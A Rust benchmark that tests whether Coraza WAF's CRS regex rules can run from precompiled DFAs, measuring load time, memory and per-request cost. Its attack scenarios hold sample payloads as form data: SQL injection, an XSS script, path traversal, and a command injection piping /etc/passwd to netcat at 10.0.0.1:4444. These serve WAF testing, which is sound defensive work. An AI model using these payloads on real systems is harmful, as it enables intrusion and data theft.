//! Throwaway experiment: can `@rx` be served from automata compiled ahead of time?
//!
//! `census <crs> <out>`: per-pattern regex compile cost, dense-DFA build feasibility and size;
//! writes each buildable DFA to `<out>` (the stand-in for control-plane "bytecode").
//! `engine <crs> <dfa-dir> <budget-bytes> <pl>`: end-to-end CRS request cost with the built-in
//! `@rx`, a wrapper using `regex`, a wrapper using the precompiled DFAs, and a ceiling where
//! every non-matching regex call costs nothing.
mod rewrite;

use std::{
    alloc::{GlobalAlloc, Layout, System},
    borrow::Cow,
    collections::{BTreeMap, HashSet},
    hint::black_box,
    path::Path,
    sync::{
        Arc, Mutex, OnceLock,
        atomic::{AtomicBool, AtomicU8, AtomicU64, AtomicUsize, Ordering::Relaxed},
    },
    time::Instant,
};

use coraza::{
    Waf,
    operators::{Operator, Outputs},
    seclang::Parser,
    transaction::Transaction,
};
#[cfg(feature = "census")]
use regex_automata::dfa::StartKind;
use regex_automata::{
    Input,
    dfa::{Automaton, dense},
};

// ---------- counting allocator ----------
struct Counting;
static LIVE: AtomicUsize = AtomicUsize::new(0);
unsafe impl GlobalAlloc for Counting {
    unsafe fn alloc(&self, layout: Layout) -> *mut u8 {
        LIVE.fetch_add(layout.size(), Relaxed);
        unsafe { System.alloc(layout) }
    }
    unsafe fn dealloc(&self, ptr: *mut u8, layout: Layout) {
        LIVE.fetch_sub(layout.size(), Relaxed);
        unsafe { System.dealloc(ptr, layout) }
    }
    unsafe fn realloc(&self, ptr: *mut u8, layout: Layout, new_size: usize) -> *mut u8 {
        LIVE.fetch_add(new_size, Relaxed);
        LIVE.fetch_sub(layout.size(), Relaxed);
        unsafe { System.realloc(ptr, layout, new_size) }
    }
}
#[global_allocator]
static GLOBAL: Counting = Counting;

// ---------- pattern handling, mirroring CompiledRx::new ----------
enum Re {
    Text(regex::Regex),
    Bytes(regex::bytes::Regex),
}

/// The exact pattern string the engine hands to `regex::Regex::new`, or `None` on the byte path.
fn text_pattern(pattern: &str, multiline: bool) -> Option<String> {
    if rewrite::spells_non_utf8_bytes(pattern) {
        return None;
    }
    let flags = if multiline { "(?sm)" } else { "(?s)" };
    Some(format!("{flags}{}", rewrite::ascii_perl_classes(pattern)))
}

fn compile_regex(pattern: &str, multiline: bool) -> Result<Re, regex::Error> {
    match text_pattern(pattern, multiline) {
        Some(full) => regex::Regex::new(&full).map(Re::Text),
        None => {
            let pattern = rewrite::unbrace_byte_escapes(&rewrite::ascii_perl_classes(pattern));
            regex::bytes::RegexBuilder::new(&pattern)
                .unicode(false)
                .dot_matches_new_line(true)
                .multi_line(multiline)
                .build()
                .map(Re::Bytes)
        },
    }
}

fn text_of(input: &[u8]) -> Cow<'_, str> {
    match std::str::from_utf8(input) {
        Ok(text) => Cow::Borrowed(text),
        Err(_) => String::from_utf8_lossy(input),
    }
}

impl Re {
    fn is_match(&self, input: &[u8]) -> bool {
        match self {
            Self::Text(regex) => regex.is_match(&text_of(input)),
            Self::Bytes(regex) => regex.is_match(input),
        }
    }
    fn captures(&self, input: &[u8], out: &mut Outputs) -> bool {
        match self {
            Self::Text(regex) => {
                let text = text_of(input);
                let Some(caps) = regex.captures(&text) else { return false };
                for (index, group) in caps.iter().take(10).enumerate() {
                    out.capture(index, group.map_or(&[][..], |g| g.as_str().as_bytes()));
                }
                true
            },
            Self::Bytes(regex) => {
                let Some(caps) = regex.captures(input) else { return false };
                for (index, group) in caps.iter().take(10).enumerate() {
                    out.capture(index, group.map_or(&[][..], |g| g.as_bytes()));
                }
                true
            },
        }
    }
}

#[cfg(feature = "census")]
fn build_dfa(full: &str, limit: usize) -> Result<dense::DFA<Vec<u32>>, String> {
    dense::Builder::new()
        .configure(
            dense::Config::new()
                .start_kind(StartKind::Unanchored)
                .dfa_size_limit(Some(limit))
                .determinize_size_limit(Some(limit)),
        )
        .build(full)
        .map_err(|error| error.to_string())
}

fn fnv(text: &str) -> u64 {
    text.bytes().fold(0xcbf2_9ce4_8422_2325, |hash, byte| (hash ^ u64::from(byte)).wrapping_mul(0x0100_0000_01b3))
}

fn dfa_file(dir: &Path, full: &str) -> std::path::PathBuf {
    dir.join(format!("{:016x}.dfa", fnv(full)))
}

/// Leak `bytes` into a 4-byte-aligned static slice, as an aligned read or mmap would give.
fn leak_aligned(bytes: &[u8]) -> &'static [u8] {
    let buffer: &'static mut [u8] = Box::leak(vec![0_u8; bytes.len() + 4].into_boxed_slice());
    let offset = (4 - (buffer.as_ptr() as usize % 4)) % 4;
    buffer[offset..offset + bytes.len()].copy_from_slice(bytes);
    &buffer[offset..offset + bytes.len()]
}

// ---------- CRS loading ----------
fn sec_lang(crs: &Path, pl: u8) -> String {
    format!(
        "SecRuleEngine On\nSecRequestBodyAccess On\nSecRequestBodyLimit 13107200\n\
         Include {setup}\n\
         SecAction \"id:900000,phase:1,pass,nolog,t:none,setvar:tx.blocking_paranoia_level={pl}\"\n\
         Include {rules}",
        setup = crs.join("crs-setup.conf.example").display(),
        rules = crs.join("rules/*.conf").display(),
    )
}

/// Patterns that appear after `"!@rx ` in the rule files (those compile without multi-line).
fn negated_patterns(crs: &Path) -> HashSet<String> {
    let mut set = HashSet::new();
    let Ok(dir) = std::fs::read_dir(crs.join("rules")) else { return set };
    for entry in dir.flatten() {
        if entry.path().extension().is_none_or(|ext| ext != "conf") {
            continue;
        }
        let text = std::fs::read_to_string(entry.path()).unwrap_or_default();
        let mut rest = text.as_str();
        while let Some(at) = rest.find("\"!@rx ") {
            rest = &rest[at + 6..];
            let bytes = rest.as_bytes();
            let mut end = 0;
            while end < bytes.len() && !(bytes[end] == b'"' && (end == 0 || bytes[end - 1] != b'\\')) {
                end += 1;
            }
            set.insert(rest[..end].to_owned());
        }
    }
    set
}

struct Never;
impl Operator for Never {
    fn evaluate(&self, _tx: &Transaction, _input: &[u8], _out: &mut Outputs) -> bool {
        false
    }
}

/// Every `@rx` argument exactly as the SecLang compiler hands it to the operator, in rule order.
fn collect_patterns(crs: &Path) -> Vec<String> {
    let seen = Arc::new(Mutex::new(Vec::new()));
    let mut parser = Parser::new();
    parser.register_operator("rx", {
        let seen = Arc::clone(&seen);
        Arc::new(move |argument| {
            seen.lock().unwrap().push(argument.to_owned());
            Ok(Box::new(Never))
        })
    });
    parser.from_string(&sec_lang(crs, 1)).expect("CRS loads");
    let patterns = seen.lock().unwrap().clone();
    patterns
}

const SHORT: [&str; 10] = [
    "user01",
    "user01@example.com",
    "save",
    "Hello from a normal account.",
    "/home/user01/profile",
    "plain",
    "en-US",
    "0123456789abcdef",
    "3",
    "false",
];

fn prose(len: usize) -> String {
    let unit = "The quarterly report is attached; please review sections 2 and 3 before Friday's call. ";
    unit.repeat(len / unit.len() + 1)[..len].to_owned()
}

fn median(values: &mut [f64]) -> f64 {
    values.sort_by(f64::total_cmp);
    values[values.len() / 2]
}

// ---------- census ----------
#[cfg(feature = "census")]
fn census(crs: &Path, out: &Path) {
    std::fs::create_dir_all(out).unwrap();
    let limit: usize = 64 << 20;
    let patterns = collect_patterns(crs);
    let negated = negated_patterns(crs);
    let entries: Vec<(String, bool)> = patterns.iter().map(|p| (p.clone(), !negated.contains(p))).collect();
    let unique: HashSet<&(String, bool)> = entries.iter().collect();
    let byte_path = entries.iter().filter(|(p, m)| text_pattern(p, *m).is_none()).count();
    println!(
        "rx operator instances: {}  unique: {}  negated(non-multiline): {}  byte-path: {}",
        entries.len(),
        unique.len(),
        entries.iter().filter(|(_, m)| !m).count(),
        byte_path
    );

    // 1. What the engine does today: one regex per instance.
    let live0 = LIVE.load(Relaxed);
    let mut compile_us = Vec::new();
    let mut regexes = Vec::new();
    let started = Instant::now();
    for (pattern, multiline) in &entries {
        let t = Instant::now();
        let regex = compile_regex(pattern, *multiline).expect("pattern compiles");
        compile_us.push(t.elapsed().as_secs_f64() * 1e6);
        regexes.push(regex);
    }
    let total_ms = started.elapsed().as_secs_f64() * 1e3;
    let live1 = LIVE.load(Relaxed);
    println!(
        "regex::Regex::new for all instances: {total_ms:.1} ms; heap held: {:.2} MiB",
        (live1 - live0) as f64 / 1048576.0
    );
    let long = prose(2048);
    let attackish = "1' OR '1'='1' -- <script>alert(1)</script> ../../etc/passwd; cat /etc/passwd | nc 10.0.0.1 4444";
    for regex in &regexes {
        for hay in SHORT.iter().copied().chain([long.as_str(), attackish]) {
            black_box(regex.is_match(hay.as_bytes()));
        }
    }
    let live2 = LIVE.load(Relaxed);
    println!(
        "heap held after warm-up searches (lazy-DFA caches): {:.2} MiB",
        (live2 - live0) as f64 / 1048576.0
    );

    // 2. Ahead-of-time dense DFA for each unique text-path pattern, in parallel.
    let mut todo: Vec<String> = unique.iter().filter_map(|(p, m)| text_pattern(p, *m)).collect();
    todo.sort();
    todo.dedup();
    let next = AtomicUsize::new(0);
    let results: Mutex<BTreeMap<String, Result<(usize, usize, f64), String>>> = Mutex::new(BTreeMap::new());
    let build_started = Instant::now();
    std::thread::scope(|scope| {
        for _ in 0..std::thread::available_parallelism().map_or(4, usize::from) {
            scope.spawn(|| {
                loop {
                    let index = next.fetch_add(1, Relaxed);
                    let Some(full) = todo.get(index) else { break };
                    let t = Instant::now();
                    let result = build_dfa(full, limit).map(|dfa| {
                        let ms = t.elapsed().as_secs_f64() * 1e3;
                        let (bytes, pad) = dfa.to_bytes_little_endian();
                        let bytes = &bytes[pad..];
                        if bytes.len() <= 4 << 20 {
                            // Only what the engine run can use; the rest would fill the disk.
                            std::fs::write(dfa_file(out, full), bytes).unwrap();
                        }
                        let sparse = dfa.to_sparse().map_or(0, |s| s.to_bytes_little_endian().len());
                        (bytes.len(), sparse, ms)
                    });
                    results.lock().unwrap().insert(full.clone(), result);
                }
            });
        }
    });
    let results = results.into_inner().unwrap();
    println!(
        "dense DFA builds (limit {} MiB each, unminimized): wall {:.1} s",
        limit >> 20,
        build_started.elapsed().as_secs_f64()
    );
    let mut sizes: Vec<(usize, usize, f64)> = results.values().filter_map(|r| r.as_ref().ok().copied()).collect();
    sizes.sort_by_key(|size| size.0);
    let failed = results.values().filter(|r| r.is_err()).count();
    println!("unique text patterns: {}  built: {}  failed (over limit): {failed}", todo.len(), sizes.len());
    println!(
        "sum of single-thread build time for the ones that built: {:.1} s",
        sizes.iter().map(|s| s.2).sum::<f64>() / 1e3
    );
    println!("budget_per_pattern\tpatterns_fitting\tcum_dense_MiB\tcum_sparse_MiB");
    for budget in [16 << 10, 64 << 10, 256 << 10, 1 << 20, 4 << 20, 16 << 20, 64 << 20, usize::MAX] {
        let fit: Vec<_> = sizes.iter().filter(|s| s.0 <= budget).collect();
        println!(
            "{}\t{}\t{:.2}\t{:.2}",
            if budget == usize::MAX { "any".to_owned() } else { format!("{}KiB", budget >> 10) },
            fit.len(),
            fit.iter().map(|s| s.0).sum::<usize>() as f64 / 1048576.0,
            fit.iter().map(|s| s.1).sum::<usize>() as f64 / 1048576.0,
        );
    }

    // 3. Per-instance table.
    let mut tsv = String::from("index\tmultiline\tpattern_len\tregex_new_us\tdfa_bytes\tsparse_bytes\tdfa_build_ms\tnote\n");
    for (index, (pattern, multiline)) in entries.iter().enumerate() {
        let row = match text_pattern(pattern, *multiline).map(|full| results.get(&full).cloned()) {
            None => "\t\t\tbyte-path".to_owned(),
            Some(Some(Ok((dense, sparse, ms)))) => format!("{dense}\t{sparse}\t{ms:.1}\t"),
            Some(Some(Err(error))) => format!("\t\t\t{}", error.replace(['\t', '\n'], " ")),
            Some(None) => "\t\t\tmissing".to_owned(),
        };
        tsv.push_str(&format!("{index}\t{multiline}\t{}\t{:.0}\t{row}\n", pattern.len(), compile_us[index]));
    }
    std::fs::write(out.join("census.tsv"), tsv).unwrap();

    // 4. Load cost of the serialized form, and isolated search speed against `regex`.
    for budget in [256_usize << 10, 1 << 20, 4 << 20] {
        let mut blobs = Vec::new();
        for (index, (pattern, multiline)) in entries.iter().enumerate() {
            let Some(full) = text_pattern(pattern, *multiline) else { continue };
            if matches!(results.get(&full), Some(Ok((size, _, _))) if *size <= budget) {
                blobs.push((index, leak_aligned(&std::fs::read(dfa_file(out, &full)).unwrap())));
            }
        }
        let t = Instant::now();
        let dfas: Vec<(usize, dense::DFA<&'static [u32]>)> =
            blobs.iter().map(|(index, blob)| (*index, dense::DFA::from_bytes(blob).expect("valid DFA").0)).collect();
        let load_ms = t.elapsed().as_secs_f64() * 1e3;
        let covered_compile_ms: f64 = dfas.iter().map(|(index, _)| compile_us[*index]).sum::<f64>() / 1e3;
        println!(
            "budget {} KiB: {} of {} instances covered; validated from_bytes for all: {load_ms:.1} ms \
             (regex compile of the same instances: {covered_compile_ms:.1} ms); bytes: {:.1} MiB",
            budget >> 10,
            dfas.len(),
            entries.len(),
            blobs.iter().map(|b| b.1.len()).sum::<usize>() as f64 / 1048576.0
        );
        for (label, hays) in [("10 short values", SHORT.to_vec()), ("one 2 KiB prose value", vec![long.as_str()])] {
            // Verdicts must agree before timing.
            for (index, dfa) in &dfas {
                for hay in &hays {
                    let want = regexes[*index].is_match(hay.as_bytes());
                    let got = dfa.try_search_fwd(&Input::new(*hay).earliest(true)).unwrap().is_some();
                    assert_eq!(want, got, "verdict differs for instance {index}");
                }
            }
            let mut regex_ns = Vec::new();
            let mut dfa_ns = Vec::new();
            for _ in 0..7 {
                let reps = 20;
                let t = Instant::now();
                for _ in 0..reps {
                    for (index, _) in &dfas {
                        for hay in &hays {
                            black_box(regexes[*index].is_match(black_box(hay.as_bytes())));
                        }
                    }
                }
                regex_ns.push(t.elapsed().as_secs_f64() * 1e9 / f64::from(reps));
                let t = Instant::now();
                for _ in 0..reps {
                    for (_, dfa) in &dfas {
                        for hay in &hays {
                            black_box(dfa.try_search_fwd(&Input::new(black_box(*hay)).earliest(true)).unwrap().is_some());
                        }
                    }
                }
                dfa_ns.push(t.elapsed().as_secs_f64() * 1e9 / f64::from(reps));
            }
            let (r, d) = (median(&mut regex_ns), median(&mut dfa_ns));
            println!("  all covered instances over {label}: regex {r:.0} ns, dense DFA {d:.0} ns, ratio {:.2}", d / r);
        }
    }
}

// ---------- engine ----------
const MODE_REGEX: u8 = 0;
const MODE_DFA: u8 = 1;
const MODE_CEILING: u8 = 2;
const MODE_COUNT: u8 = 3;
static MODE: AtomicU8 = AtomicU8::new(MODE_REGEX);
static CALLS: AtomicU64 = AtomicU64::new(0);
static BYTES: AtomicU64 = AtomicU64::new(0);
static DFA_CALLS: AtomicU64 = AtomicU64::new(0);
static HITS: AtomicU64 = AtomicU64::new(0);
static MISMATCH: AtomicU64 = AtomicU64::new(0);
static REGEX_COMPILE_NS: AtomicU64 = AtomicU64::new(0);
static DFA_LOAD_NS: AtomicU64 = AtomicU64::new(0);
static REGISTRY: Mutex<Vec<Arc<Inner>>> = Mutex::new(Vec::new());

struct Inner {
    pattern: String,
    multiline: bool,
    regex: OnceLock<Re>,
    dfa: Option<dense::DFA<&'static [u32]>>,
    seen_true: AtomicBool,
}

impl Inner {
    fn regex(&self) -> &Re {
        self.regex.get_or_init(|| {
            let t = Instant::now();
            let regex = compile_regex(&self.pattern, self.multiline).expect("pattern compiles");
            REGEX_COMPILE_NS.fetch_add(t.elapsed().as_nanos() as u64, Relaxed);
            regex
        })
    }
    fn full(&self, input: &[u8], out: &mut Outputs) -> bool {
        if out.wants_captures() { self.regex().captures(input, out) } else { self.regex().is_match(input) }
    }
    fn dfa_match(dfa: &dense::DFA<&'static [u32]>, input: &[u8]) -> bool {
        let text = text_of(input);
        matches!(dfa.try_search_fwd(&Input::new(&*text).earliest(true)), Ok(Some(_)))
    }
}

struct XRx(Arc<Inner>);
impl Operator for XRx {
    fn evaluate(&self, _tx: &Transaction, input: &[u8], out: &mut Outputs) -> bool {
        let inner = &*self.0;
        match MODE.load(Relaxed) {
            MODE_DFA => match &inner.dfa {
                Some(dfa) => Inner::dfa_match(dfa, input) && inner.full(input, out),
                None => inner.full(input, out),
            },
            MODE_CEILING => inner.seen_true.load(Relaxed) && inner.full(input, out),
            MODE_COUNT => {
                CALLS.fetch_add(1, Relaxed);
                BYTES.fetch_add(input.len() as u64, Relaxed);
                let hit = inner.regex().is_match(input);
                if let Some(dfa) = &inner.dfa {
                    DFA_CALLS.fetch_add(1, Relaxed);
                    if Inner::dfa_match(dfa, input) != hit {
                        MISMATCH.fetch_add(1, Relaxed);
                    }
                }
                if hit {
                    HITS.fetch_add(1, Relaxed);
                    inner.seen_true.store(true, Relaxed);
                }
                inner.full(input, out)
            },
            _ => inner.full(input, out),
        }
    }
}

/// Build a WAF whose `@rx` is the wrapper. `dfa_dir` = None means regex only, compiled eagerly.
fn custom_waf(crs: &Path, pl: u8, dfa_dir: Option<(&Path, usize)>, register: bool) -> Waf {
    let negated = Arc::new(negated_patterns(crs));
    let dfa_dir = dfa_dir.map(|(dir, budget)| (dir.to_owned(), budget));
    // Only open files that exist: node's WASI layer crashed on the probing opens.
    let present: HashSet<std::ffi::OsString> = dfa_dir
        .as_ref()
        .and_then(|(dir, _)| std::fs::read_dir(dir).ok())
        .map(|entries| entries.flatten().map(|entry| entry.file_name()).collect())
        .unwrap_or_default();
    let mut parser = Parser::new();
    parser.register_operator(
        "rx",
        Arc::new(move |argument| {
            let multiline = !negated.contains(argument);
            let mut dfa = None;
            if let Some((dir, budget)) = &dfa_dir
                && let Some(full) = text_pattern(argument, multiline)
                && dfa_file(dir, &full).file_name().is_some_and(|name| present.contains(name))
                && let Ok(bytes) = std::fs::read(dfa_file(dir, &full))
                && bytes.len() <= *budget
            {
                if cfg!(target_arch = "wasm32") && std::env::args().any(|a| a == "--trace") {
                    eprintln!("read {} bytes for {:016x}", bytes.len(), fnv(&full));
                }
                let blob = leak_aligned(&bytes);
                let t = Instant::now();
                let parsed = dense::DFA::from_bytes(blob);
                if cfg!(target_arch = "wasm32") && std::env::args().any(|a| a == "--trace") {
                    eprintln!("  from_bytes ok={} {:?}", parsed.is_ok(), parsed.as_ref().err().map(ToString::to_string));
                }
                dfa = Some(parsed.map_err(|e| e.to_string())?.0);
                DFA_LOAD_NS.fetch_add(t.elapsed().as_nanos() as u64, Relaxed);
            }
            let inner = Arc::new(Inner {
                pattern: argument.to_owned(),
                multiline,
                regex: OnceLock::new(),
                dfa,
                seen_true: AtomicBool::new(false),
            });
            if inner.dfa.is_none() {
                // No automaton: the regex is needed at load, as today.
                inner.regex();
            }
            if register {
                REGISTRY.lock().unwrap().push(Arc::clone(&inner));
            }
            Ok(Box::new(XRx(inner)))
        }),
    );
    parser.from_string(&sec_lang(crs, pl)).expect("CRS loads");
    parser.into_waf().expect("WAF builds")
}

fn builtin_waf(crs: &Path, pl: u8) -> Waf {
    let mut parser = Parser::new();
    parser.from_string(&sec_lang(crs, pl)).expect("CRS loads");
    parser.into_waf().expect("WAF builds")
}

fn form_encode(value: &str) -> String {
    let mut out = String::new();
    for byte in value.bytes() {
        match byte {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => out.push(char::from(byte)),
            b' ' => out.push('+'),
            _ => out.push_str(&format!("%{byte:02X}")),
        }
    }
    out
}

fn body(extra: &[(&str, &str)]) -> Vec<u8> {
    let base = [
        ("username", "user01"),
        ("email", "user01@example.com"),
        ("action", "save"),
        ("comment", "Hello from a normal account."),
        ("path", "/home/user01/profile"),
        ("query", "plain"),
        ("lang", "en-US"),
        ("token", "0123456789abcdef"),
        ("page", "3"),
        ("debug", "false"),
    ];
    let mut body = String::new();
    for (key, value) in base.iter().chain(extra) {
        if !body.is_empty() {
            body.push('&');
        }
        body.push_str(&form_encode(key));
        body.push('=');
        body.push_str(&form_encode(value));
    }
    body.into_bytes()
}

/// Phases 1 and 2 of one request, the same shape as `coraza/benches/micro.rs::phase12`.
fn phase12(waf: &Waf, body: &[u8]) -> Transaction {
    let mut tx = waf.new_transaction();
    tx.process_uri("/bench/form?page=3&lang=en-US", "POST", "HTTP/1.1");
    for (key, value) in [
        ("Host", "bench.example.com"),
        ("Content-Type", "application/x-www-form-urlencoded"),
        ("User-Agent", "micro-bench/1.0"),
        ("Accept", "text/html,application/xhtml+xml"),
        ("Accept-Language", "en-US,en;q=0.9"),
        ("Referer", "https://bench.example.com/form"),
        ("Origin", "https://bench.example.com"),
        ("Connection", "keep-alive"),
        ("X-Request-Id", "0123456789abcdef"),
        ("X-Forwarded-For", "192.0.2.1"),
        ("X-Forwarded-Proto", "https"),
        ("Accept-Encoding", "gzip, deflate"),
        ("Cache-Control", "no-cache"),
        ("Cookie", "session=abcdef0123456789; theme=light; lang=en; tz=UTC; flag=1"),
    ] {
        tx.add_request_header(key, value);
    }
    tx.add_request_header("Content-Length", body.len().to_string());
    tx.set_server_name("bench.example.com");
    tx.process_request_headers();
    black_box(tx.process_request_body(body));
    tx
}

fn verdict(tx: &Transaction) -> (Vec<i32>, Option<(i32, u16)>) {
    (
        tx.matched_rules().iter().map(|matched| matched.rule.id()).collect(),
        tx.interruption().map(|i| (i.rule_id, i.status)),
    )
}

fn time_load(label: &str, mut build: impl FnMut() -> Waf) -> Waf {
    let mut ms = Vec::new();
    let mut waf = None;
    for _ in 0..5 {
        drop(waf.take()); // one WAF alive at a time
        let t = Instant::now();
        let built = build();
        ms.push(t.elapsed().as_secs_f64() * 1e3);
        waf = Some(built);
    }
    let (min, max) = (ms.iter().copied().fold(f64::MAX, f64::min), ms.iter().copied().fold(0.0, f64::max));
    println!("load {label}: median {:.1} ms [{min:.1}-{max:.1}]", median(&mut ms));
    waf.unwrap()
}

fn engine(crs: &Path, dfa_dir: &Path, budget: usize, pl: u8) {
    println!("== engine: PL{pl}, DFA budget {} KiB per pattern ==", budget >> 10);
    let live = LIVE.load(Relaxed);
    let builtin = time_load("built-in @rx", || builtin_waf(crs, pl));
    println!("  heap held by the built-in WAF: {:.1} MiB", (LIVE.load(Relaxed) - live) as f64 / 1048576.0);

    REGEX_COMPILE_NS.store(0, Relaxed);
    let _ = time_load("wrapper, regex compiled at load", || custom_waf(crs, pl, None, false));
    println!("  of which regex::Regex::new: {:.1} ms per load", REGEX_COMPILE_NS.load(Relaxed) as f64 / 5e6);

    REGEX_COMPILE_NS.store(0, Relaxed);
    DFA_LOAD_NS.store(0, Relaxed);
    let _ = time_load("wrapper, DFA from_bytes at load, regex lazy", || custom_waf(crs, pl, Some((dfa_dir, budget)), false));
    println!(
        "  of which DFA::from_bytes (validating): {:.1} ms, regex::Regex::new for uncovered patterns: {:.1} ms per load",
        DFA_LOAD_NS.load(Relaxed) as f64 / 5e6,
        REGEX_COMPILE_NS.load(Relaxed) as f64 / 5e6
    );

    let custom = custom_waf(crs, pl, Some((dfa_dir, budget)), true);
    let registry = REGISTRY.lock().unwrap().clone();
    println!(
        "rx instances: {}  with DFA: {}",
        registry.len(),
        registry.iter().filter(|inner| inner.dfa.is_some()).count()
    );
    for inner in &registry {
        inner.regex(); // steady state: every regex exists in every mode
    }

    let long = prose(2048);
    let scenarios: Vec<(&str, Vec<u8>)> = vec![
        ("benign 10 args", body(&[])),
        ("benign + 2 KiB prose arg", body(&[("notes", &long)])),
        (
            "attack args",
            body(&[
                ("q", "1' OR '1'='1' -- "),
                ("html", "<script>alert(document.cookie)</script>"),
                ("file", "../../../../etc/passwd"),
                ("cmd", "; cat /etc/passwd | nc 10.0.0.1 4444"),
            ]),
        ),
    ];

    for (name, body) in &scenarios {
        let reference = verdict(&phase12(&builtin, body));
        for inner in &registry {
            inner.seen_true.store(false, Relaxed);
        }
        for counter in [&CALLS, &BYTES, &DFA_CALLS, &HITS, &MISMATCH] {
            counter.store(0, Relaxed);
        }
        MODE.store(MODE_COUNT, Relaxed);
        let counted = verdict(&phase12(&custom, body));
        println!(
            "-- {name}: body {} B; matched rules {}; interruption {:?}",
            body.len(),
            reference.0.len(),
            reference.1
        );
        println!(
            "   @rx calls {}  bytes scanned {}  calls with a DFA {}  regex hits {}  DFA/regex verdict mismatches {}",
            CALLS.load(Relaxed),
            BYTES.load(Relaxed),
            DFA_CALLS.load(Relaxed),
            HITS.load(Relaxed),
            MISMATCH.load(Relaxed)
        );
        let mut same = counted == reference;
        for mode in [MODE_REGEX, MODE_DFA, MODE_CEILING] {
            MODE.store(mode, Relaxed);
            same &= verdict(&phase12(&custom, body)) == reference;
        }
        println!("   verdict identical to built-in in every mode: {same}");

        // Calibrate, then alternate the four configurations.
        MODE.store(MODE_REGEX, Relaxed);
        let t = Instant::now();
        for _ in 0..20 {
            black_box(phase12(&builtin, body));
        }
        let iterations = ((0.25 / (t.elapsed().as_secs_f64() / 20.0)) as usize).max(20);
        let configs: [(&str, Option<u8>); 4] = [
            ("built-in @rx", None),
            ("wrapper+regex", Some(MODE_REGEX)),
            ("wrapper+DFA", Some(MODE_DFA)),
            ("ceiling (misses free)", Some(MODE_CEILING)),
        ];
        let mut samples = vec![Vec::new(); configs.len()];
        for round in 0..9 {
            for step in 0..configs.len() {
                let which = (round + step) % configs.len();
                let waf = match configs[which].1 {
                    None => &builtin,
                    Some(mode) => {
                        MODE.store(mode, Relaxed);
                        &custom
                    },
                };
                let t = Instant::now();
                for _ in 0..iterations {
                    black_box(phase12(waf, body));
                }
                samples[which].push(t.elapsed().as_secs_f64() * 1e6 / iterations as f64);
            }
        }
        let base = median(&mut samples[0].clone());
        for (which, (label, _)) in configs.iter().enumerate() {
            let values = &mut samples[which];
            let (min, max) = (values.iter().copied().fold(f64::MAX, f64::min), values.iter().copied().fold(0.0, f64::max));
            let mid = median(values);
            println!("   {label:<24} {mid:>8.1} us/request [{min:.1}-{max:.1}]  x{:.3} of built-in", mid / base);
        }
    }
}

/// Loop one configuration forever-ish for `perf record`.
fn spin(crs: &Path, pl: u8, seconds: f64) {
    let waf = builtin_waf(crs, pl);
    let body = body(&[]);
    let t = Instant::now();
    let mut count = 0_u64;
    while t.elapsed().as_secs_f64() < seconds {
        for _ in 0..50 {
            black_box(phase12(&waf, &body));
        }
        count += 50;
    }
    println!("spin: {count} requests, {:.1} us/request", t.elapsed().as_secs_f64() * 1e6 / count as f64);
}

fn scenario_body(name: &str) -> Vec<u8> {
    let long = prose(2048);
    match name {
        "benign" => body(&[]),
        "prose" => body(&[("notes", &long)]),
        "attack" => body(&[
            ("q", "1' OR '1'='1' -- "),
            ("html", "<script>alert(document.cookie)</script>"),
            ("file", "../../../../etc/passwd"),
            ("cmd", "; cat /etc/passwd | nc 10.0.0.1 4444"),
        ]),
        other => panic!("unknown scenario {other}"),
    }
}

/// One configuration, one scenario, `n` requests: meant to run under `perf stat`.
/// `n = 0` gives the fixed cost (load, calibration) to subtract.
fn one(crs: &Path, dfa_dir: &Path, budget: usize, pl: u8, config: &str, scenario: &str, n: usize) {
    let body = scenario_body(scenario);
    let waf = if config == "builtin" {
        builtin_waf(crs, pl)
    } else {
        let waf = custom_waf(crs, pl, Some((dfa_dir, budget)), true);
        for inner in REGISTRY.lock().unwrap().iter() {
            inner.regex();
        }
        MODE.store(MODE_COUNT, Relaxed);
        black_box(phase12(&waf, &body));
        MODE.store(
            match config {
                "regex" => MODE_REGEX,
                "dfa" => MODE_DFA,
                "ceiling" => MODE_CEILING,
                other => panic!("unknown config {other}"),
            },
            Relaxed,
        );
        waf
    };
    for _ in 0..3 {
        black_box(phase12(&waf, &body)); // warm caches in every configuration, n = 0 included
    }
    let t = Instant::now();
    for _ in 0..n {
        black_box(phase12(&waf, &body));
    }
    if n > 0 {
        println!("{config}\t{scenario}\twall_us_per_request\t{:.1}", t.elapsed().as_secs_f64() * 1e6 / n as f64);
    }
}

/// One cold load in a fresh process: meant to run under `perf stat`.
fn load(crs: &Path, dfa_dir: &Path, budget: usize, pl: u8, variant: &str) {
    let t = Instant::now();
    let waf = match variant {
        "builtin" => builtin_waf(crs, pl),
        "regex" => custom_waf(crs, pl, None, false),
        "dfa" => custom_waf(crs, pl, Some((dfa_dir, budget)), false),
        "none" => return,
        other => panic!("unknown variant {other}"),
    };
    println!(
        "{variant}\tload_wall_ms\t{:.1}\tregex_new_ms\t{:.1}\tdfa_from_bytes_ms\t{:.1}\trules\t{}",
        t.elapsed().as_secs_f64() * 1e3,
        REGEX_COMPILE_NS.load(Relaxed) as f64 / 1e6,
        DFA_LOAD_NS.load(Relaxed) as f64 / 1e6,
        waf.rule_count()
    );
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    match args.get(1).map(String::as_str) {
        #[cfg(feature = "census")]
        Some("census") => census(Path::new(&args[2]), Path::new(&args[3])),
        Some("engine") => engine(
            Path::new(&args[2]),
            Path::new(&args[3]),
            args[4].parse().expect("budget bytes"),
            args[5].parse().expect("paranoia level"),
        ),
        Some("one") => one(
            Path::new(&args[2]),
            Path::new(&args[3]),
            args[4].parse().expect("budget bytes"),
            args[5].parse().expect("paranoia level"),
            &args[6],
            &args[7],
            args[8].parse().expect("request count"),
        ),
        Some("load") => load(
            Path::new(&args[2]),
            Path::new(&args[3]),
            args[4].parse().expect("budget bytes"),
            args[5].parse().expect("paranoia level"),
            &args[6],
        ),
        Some("spin") => spin(Path::new(&args[2]), args[3].parse().expect("pl"), args[4].parse().expect("seconds")),
        _ => eprintln!("usage: rxexp census <crs> <out> | engine <crs> <dfa-dir> <budget-bytes> <pl> | spin <crs> <pl> <seconds>"),
    }
}
